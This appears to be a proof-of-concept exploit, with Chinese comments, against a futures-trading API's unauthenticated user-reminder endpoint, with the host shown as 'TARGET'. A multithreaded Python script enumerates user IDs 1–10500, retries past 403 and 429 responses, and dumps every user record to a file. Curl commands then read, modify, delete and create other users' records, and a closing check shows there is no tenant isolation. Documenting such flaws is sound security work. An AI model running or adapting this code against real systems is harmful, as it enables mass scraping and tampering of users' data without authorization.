```python
# 用法：python3 enum_full.py  （改 BASE 与三个路由头）
import json, time, urllib.request, concurrent.futures as cf

BASE="https://TARGET/futures/fapi/market/v1/public/event/reminder/settings/user/"
H={"platform":"ANDROID","version":"2.8.3","tenantId":"4","User-Agent":"Mozilla/5.0 (Linux; Android 13)"}

def get(uid, tries=3):
    for i in range(tries):
        try:
            req=urllib.request.Request(BASE+str(uid), headers=H)
            with urllib.request.urlopen(req, timeout=20) as r:
                j=json.loads(r.read().decode('utf-8','replace'))
            return uid, j.get('code'), j.get('data')
        except urllib.error.HTTPError as e:
            if e.code in (403,429,502,503):
                time.sleep(1.5*(i+1)); continue
            return uid, e.code, None
        except Exception:
            time.sleep(1.0*(i+1))
    return uid, 'ERR', None

hits=[]
with cf.ThreadPoolExecutor(max_workers=8) as ex:
    for uid, code, data in ex.map(get, range(1, 10501)):
        if isinstance(data, dict) and data.get('userId') is not None:
            hits.append(data)
json.dump(hits, open('reminder_dump.json','w'), ensure_ascii=False, indent=1)
print('TOTAL', len(hits))
```

写面验证（真实用户先用 GET 存档，改完必须还原）：
```bash
# 读
curl -s "https://TARGET/futures/fapi/market/v1/public/event/reminder/settings/user/50" \
  -H "platform: ANDROID" -H "version: 2.8.3" -H "tenantId: 4"
# 改（id 为记录主键，userId/tenantId 随便填，只要非空）
curl -s -X POST "https://TARGET/futures/fapi/market/v1/public/event/reminder/settings/update" \
  -H "platform: ANDROID" -H "version: 2.8.3" -H "tenantId: 4" -H "Content-Type: application/json" \
  -d '{"id":159,"userId":51,"tenantId":0,"openingReminderEnabled":true,"openingReminderMinutes":777,"closingReminderEnabled":true,"closingReminderMinutes":888}'
# 删（按路径 userId）
curl -s -X DELETE "https://TARGET/futures/fapi/market/v1/public/event/reminder/settings/user/900000301" \
  -H "platform: ANDROID" -H "version: 2.8.3" -H "tenantId: 4"
# 增
curl -s -X POST "https://TARGET/futures/fapi/market/v1/public/event/reminder/settings/create" \
  -H "platform: ANDROID" -H "version: 2.8.3" -H "tenantId: 4" -H "Content-Type: application/json" \
  -d '{"userId":900000301,"tenantId":0,"openingReminderEnabled":true,"openingReminderMinutes":11,"closingReminderEnabled":false,"closingReminderMinutes":22}'
```
配套检查：同接口带 tenantId:0/1/99/不带头 响应应逐字节相同（证明无租户隔离）；路径参数 1'/1.5/abc 返回 invalid param（Long 类型校验，不是 SQLi）。